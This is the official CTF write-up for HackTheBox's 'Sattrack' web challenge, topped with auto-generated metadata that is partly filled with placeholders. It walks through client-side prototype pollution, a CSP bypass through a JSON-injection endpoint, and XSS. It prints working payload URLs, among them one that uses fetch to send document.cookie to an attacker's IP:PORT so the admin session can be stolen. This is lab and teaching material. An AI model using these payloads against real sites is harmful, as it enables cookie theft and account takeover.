---
title: "README"
contest: "bug-bounty-ctf-2025"
year: "2025"
difficulty: "medium"
vuln_type: "reverse_mobile"
attack_chain: "js → js → **Checks for the `message` parameter** in the URL."
key_payload: "|"
one_liner: "README"
lesson: "|"
quality: "medium"
full_path: "bug-bounty-ctf-2025-README.full.md"
meta_path: "bug-bounty-ctf-2025-README.meta.md"
images_removed: true
images_removed_count: 23
schema_version: "v3.1.0-GitHub-Import"
summary: "README"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 6
images_count: 23
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/hackthebox/bug-bounty-ctf/blob/main/bug-bounty-ctf/web/sattrack/README.md"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（bug-bounty-ctf-2025）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: bug-bounty-ctf-2025"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# README

<img src="../../assets/banner.png" style="zoom: 80%;" align=center />

<img src="../../assets/htb.png" style="zoom: 80%;" align='left' /><font size="5">Sattrack</font>

  30<sup>th</sup> June 2025

  Prepared By: lordrukie

  Challenge Author: lordrukie

  Difficulty: <font color=orange>Medium</font>

  Classification: Official

## Synopsis  
Prototype Pollution in client-side JavaScript leads to XSS and CSP bypass using JSON injection, allowing admin cookie theft and access to the flag.

## Skills Required  
- JavaScript vulnerability analysis  
- Prototype pollution exploitation  
- Client-side CSP bypass techniques  
- JSON injection understanding  
- Basic XSS payload crafting  
- Cookie theft & session hijacking  

## Skills Demonstrated  
- Exploiting client-side prototype pollution  
- Leveraging JS_FILES config for script injection  
- Bypassing CSP via internal JSON-reflecting endpoint  
- Executing XSS to exfiltrate non-HttpOnly cookies  

## Description

Welcome to the Sattrack Bug Bounty Invitational for Authorized Users!

**Sattrack** is a premier platform dedicated to monitoring satellite data, exclusively available to our selected authorized partners.

We invite you to participate in our limited bug bounty program, aimed at identifying and addressing any security vulnerabilities within our application. Your contributions are invaluable in helping us maintain the integrity and security of our services.

You may use `partner@rockyou.xyz:partn3r123` as a valid credentials.

To ensure optimal site performance, we have established a dedicated support page at `/report`. Here, you can submit the URLs of any issues (non-security related) you encounter, and our admin team will promptly investigate and provide assistance.

Good luck, and thank you for your participation!


## How to Solve

In this challenge, we were given an application with 4 main routes: 
1. /
2. /partner/
3. /admin/
4. /report

### Main site

In This pages, there were several navigation found.

![alt text](assets/image.png)

There was two login method, `admin` and `partner` 

![alt text](assets/image-1.png)

If we try to login with invalid credentials, it would display error message based on the query param `message`

![alt text](assets/image-2.png)

However if we try to modify the message content, it display nothing!

![alt text](assets/image-3.png)

In the source, we found javascript code below.

```js
<script>
    window.currentRole = window.currentRole || '';
    var settings = {};

    function mergeObjects(target, source) {
        let depth = 0;
        function merge(target, source) {
            if (depth > 10) return target;
            depth++;
            for (let key in source) {
                if (typeof source[key] === 'object' && source[key] !== null) {
                    target[key] = merge(target[key] || {}, source[key]);
                } else {
                    target[key] = source[key];
                }
            }
            return target;
        }
        return merge(target, source);
    }

    async function validateMessage(message) {
        const settings = window.settings.ALLOWED_MESSAGES ? window.settings : await retrieveSettings();

        if (settings.ALLOWED_MESSAGES) {
            return Object.values(settings.ALLOWED_MESSAGES).some(allowedMessage => allowedMessage === message.text) ? message : null;
        }
        return null;
    }

    async function retrieveSettings() {
        console.log("Retrieving settings");
        try {
            const response = await fetch('/api/config');
            return await response.json();
        } catch (error) {
            console.error("Failed to fetch settings:", error);
            return {
                JS_FILES: [],
                ALLOWED_MESSAGES: []
            };
        }
    }

    async function loadScripts() {
        console.log("Loading scripts");
        const settings = window.settings.JS_FILES ? window.settings : await retrieveSettings();
        try {
            if (settings.JS_FILES) {
                await Promise.all(Object.values(settings.JS_FILES).map(src => {
                    return new Promise((resolve, reject) => {
                        const script = document.createElement("script");
                        script.src = src;
                        script.onload = resolve;
                        script.onerror = reject;
                        document.body.appendChild(script);
                    });
                }));
            }
        } catch (error) {
            console.error("Failed to load scripts:", error);
        } finally {
            console.log("Scripts loaded");
        }
    }

    async function startApplication() {
        const params = new URLSearchParams(window.location.search);
        const userMessage = params.get('message');
        let isValidated = false;
        let defaultConfig = { text: "" };
        try {
            const userConfig = JSON.parse(decodeURIComponent(userMessage));
            
            let config = mergeObjects(defaultConfig, userConfig);
            
            if (await validateMessage(config)) {
                isValidated = true;
            } else {
                isValidated = false;
            }
        } catch (e) {
            console.error("Error processing message:", e);
        }

        await loadScripts();
        if (isValidated) {
            console.log("Validated");
            showError(defaultConfig.text);
        } else if (!isLoaded && userMessage !== null) {
            console.log("Not validated");
            showError("Invalid message!");
        }
    }

    let isLoaded = false;
    window.addEventListener('DOMContentLoaded', async () => {

        if (isLoaded) return;
        isLoaded = true;

        await startApplication();
        
    }, );

    document.getElementById('loginForm').removeEventListener('submit', function(){});
</script>

```

When the DOM is fully loaded, the `startApplication()` function is invoked. This function performs the following tasks:
1. **Checks for the `message` parameter** in the URL.
2. **Merges objects** using the `mergeObjects` function.
3. **Validates the message** using the `validateMessage` function.

The `validateMessage` function attempts to load server-side configuration via the `retrieveSettings` function and verifies whether the user's message is valid and unmodified.

The `retrieveSettings` function fetches the server configuration from `/api/config` with following response
![](assets/image-5a.png)

The `startApplication()` function also calls the `loadScripts()` function, which checks if `window.settings.JS_FILES` is defined. If not, it fetches the configuration again using `retrieveSettings()` and dynamically creates `<script>` tags for each URL specified in the `JS_FILES` array.

This implementation have two major issues. 

First, it uses the `mergeObject` function, which performs a deep merge of two objects. If an attacker can control the merged object (in this case, the `message` parameter), they can manipulate the global object prototype, leading to prototype pollution.

Second, the ternary operation for the `settings` parameter is executed **after** the merging function. As a result, it becomes possible to pollute an undefined object (in this case, `JS_FILES`) and inject arbitrary values into it.

> We can also overwrite system config for `ALLOWED_MESSAGES`, however we can't really do much since the message is displayed using `textContent` instead of `innerHTML`.
> ```js
> function showError(message) {
>     const errorDisplay = document.getElementById("errorDisplay");
>     const messageText = errorDisplay.querySelector('.message-text');
>     
>     if (messageText) {
>         messageText.textContent = message;
>     ...
>     }
> ...
> }
>```

to demonstrate the attack, user can try this payload to the browser console. This will pollute `JS_CONFIG` and load arbitrary script instead of script from the server config

```js
window.settings = {};

function retrieveSettings() {
    const serverSettings = {
        JS_FILES: ["https://good-site.com/script.js"] 
    };

    return serverSettings;
}



function mergeObjects(target, source) {
    let depth = 0;
    function merge(target, source) {
        if (depth > 10) return target;
        depth++;
        for (let key in source) {
            if (typeof source[key] === 'object' && source[key] !== null) {
                target[key] = merge(target[key] || {}, source[key]);
            } else {
                target[key] = source[key];
            }
        }
        return target;
    }
    return merge(target, source);
}

function startApplication() {

    const userMessage = '{%20"__proto__":%20{%20"JS_FILES":%20["https://malicious-site.com/script.js"]%20}%20}'
    const userConfig = JSON.parse(decodeURIComponent(userMessage));
    const defaultConfig = { text: "" };
    const mergedConfig = mergeObjects(defaultConfig, userConfig);

    loadScripts();
}



function loadScripts() {
    const settings = window.settings.JS_FILES ? window.settings : retrieveSettings();
    console.log(settings)
    if (settings) {
        Promise.all(Object.values(settings.JS_FILES).map(src => {
            return new Promise((resolve, reject) => {
                console.log("Loading scripts from:", src);
            });
        }));
    }
    else {
        console.log("No scripts to load.");
    }
}


startApplication()
```

![alt text](assets/image-6a.png)

Although now we had abilities to pollute the global config for javascript files, we had another problem. Our controlld script source were limited due to CSP configuration

![alt text](assets/image-4.png)

If we check in the [CSP Evaluator](https://csp-evaluator.withgoogle.com/), we can found that there were several weak CSP configuration.

![alt text](assets/image-5.png)

The CSP can be bypassed if we found JSONP, arbitrary file upload, or other way to refelct out input in the site. Let's continue with the enumeration.


### /partner

We are given credentials for partner account, which can be used to login from the main domain. We will be redirected into `/partner` after succesfully login.

![alt text](assets/image-6.png)

There's a `Share Data` button in every page, which can be used to share current dashboard data.

![alt text](assets/image-7.png)

Aparently, this endpoint can be accessed without any authentication, and will display the content in JSON format

![alt text](assets/image-8.png)

It seems like user parameter `type` is being used to construct the JSON Key, and `data` parameter is used as it's value.

After a bit of fuzzing, we can found that the `type` parameter is vulnerble to JSON injection, which allowed us to insert arbitrary data.

![alt text](assets/image-9.png)

The Content-Type is always `text-plain` so we can't render html tags.

![alt text](assets/image-10.png)

![alt text](assets/image-11.png)


Aparently, Javascript can accept empty object without error.

![alt text](assets/image-14a.png)

Since we can controll the value of `type` parameter, we can close the previous curly bracked, and inject malicious code.

To create a valid payload that can be used to execute javascript, following content can be used.

```
http://127.0.0.1/partner/share?type=%22}alert(1337)//&data=%22}abc
```

If the response is used as a javascript file, then alert will pop up. To demonstrate the attack, we can put the response to browser console.

![alt text](assets/image-12.png)

This is a good sign, as we need to bypass CSP protection from main site. This endopint can be used as a script source, so it will be interpreted as a javascript instead of plain text.

We can use following url to trigger alert from the main domain

```
http://127.0.0.1/login?message={%22text%22:%20%22Invalid%20email%20or%20password%22,%22__proto__%22:%20{%22JS_FILES%22:%20[%22http://127.0.0.1/partner/share?type=\%22}%20alert(1337)%20//%22,%20%22/static/js/login.js%22]}}
```

![alt text](assets/image-13.png)

Now we need to escalate the XSS to something else. If we see in the cookie of an logged in user, we can clearly see that HttpOnly flag is not set.

![alt text](assets/image-14.png)

So if we can trick authenticated users to visit our XSS payload, then we can capture their cookies as well.

to performing that, we can modify the payload to this

```
http://127.0.0.1/login?message={%22text%22:%20%22Invalid%20email%20or%20password%22,%22__proto__%22:%20{%22JS_FILES%22:%20[%22http://127.0.0.1/partner/share?type=\%22}%20fetch(`http://IP:PORT/?cookie=${document.cookie}`)%20//%22,%20%22/static/js/login.js%22]}}
```

and we can capture the cookie of authenticated users.

![alt text](assets/image-15.png)


### /report

This site can be used to specify links that will be opened by admin users. If we try to input random url, it will ask for correct format with the specified regex rule

![alt text](assets/image-16.png)

If we input correct regex, it says that admin will check the URL ASAP.

![alt text](assets/image-17.png)

So this feature can be used to simulate admin visit to our specified URL. We can try to input the same payload to steal admin cookies.

After we got the admin cookies, now we can use it in our browser. 

We can visit `/admin` to access admin pages

![alt text](assets/image-18.png)

Flag is located in the `User Management` dashboard.

![alt text](assets/image-19.png)
